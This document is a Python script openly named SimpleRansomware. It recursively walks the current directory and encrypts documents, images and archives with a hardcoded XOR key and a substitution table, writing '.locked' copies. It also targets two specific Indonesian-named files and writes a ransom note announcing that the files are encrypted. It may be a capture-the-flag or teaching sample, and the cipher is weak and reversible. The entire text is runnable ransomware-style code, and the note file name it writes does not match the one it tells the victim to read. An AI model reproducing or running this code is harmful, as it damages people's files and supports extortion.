import os
import sys
import time

class SimpleRansomware:
    def __init__(self):
        self.file_signature = b"ENCRYPTED_BY_SIGMA_v2"
        self.encrypted_ext = ".locked"
        self.xor_key = b'kapannikah'
        
    def create_substitution_table(self):
        sub_table = bytearray(256)
        for i in range(256):
            sub_table[i] = (i * 17 + 53) % 256  
        return bytes(sub_table)
    
    def xor_encrypt(self, data, key):
        if isinstance(key, str):
            key = key.encode()
        elif isinstance(key, bytearray):
            key = bytes(key)

        key_len = len(key)
        if key_len == 0:
            raise ValueError("XOR key must not be empty")

        encrypted = bytearray()
        for i, byte in enumerate(data):
            encrypted.append(byte ^ key[i % key_len])
        return bytes(encrypted)
    
    def substitute_bytes(self, data, sub_table):
        substituted = bytearray()
        for byte in data:
            substituted.append(sub_table[byte])
        return bytes(substituted)
    
    def encrypt_file(self, filename):
        try:
            with open(filename, 'rb') as f:
                original_data = f.read()
            
            if len(original_data) == 0:
                return False
            
            layer1 = self.xor_encrypt(original_data, self.xor_key)
            
            sub_table = self.create_substitution_table()
            layer2 = self.substitute_bytes(layer1, sub_table)
            
            final_data = self.file_signature + layer2
            
            encrypted_filename = filename + self.encrypted_ext
            with open(encrypted_filename, 'wb') as f:
                f.write(final_data)
            
            print(f"[+] Encrypted: {filename}")
            return True
            
        except Exception as e:
            print(f"[-] Error encrypting {filename}: {e}")
            return False
    
    def create_ransom_note(self):
        note = """
=== YOUR FILES HAVE BEEN ENCRYPTED ===

All your important files have been encrypted using a strong encryption algorithm.

            Good luck!
"""
        with open("README.txt", "w") as f:
            f.write(note)

def scan_and_encrypt():
    malware = SimpleRansomware()
    
    target_extensions = ['.txt', '.pdf', '.docx', '.jpg', '.png', '.zip']
    
    important_files = ['list_undangan.txt', 'penting.zip']
    
    encrypted_count = 0
    
    for file in important_files:
        if os.path.exists(file):
            if malware.encrypt_file(file):
                encrypted_count += 1
    
    for root, dirs, files in os.walk('.'):
        for file in files:
            if any(file.endswith(ext) for ext in target_extensions):
                filepath = os.path.join(root, file)
                if malware.encrypt_file(filepath):
                    encrypted_count += 1
    
    malware.create_ransom_note()
    
    print(f"\n[!] Encryption complete: {encrypted_count} files encrypted")
    print("[!] Read READ_ME.txt for instructions")

if __name__ == "__main__":
    print("Initializing system...")
    time.sleep(1)
    print("Scanning for files...")
    time.sleep(0.5)
    
    scan_and_encrypt()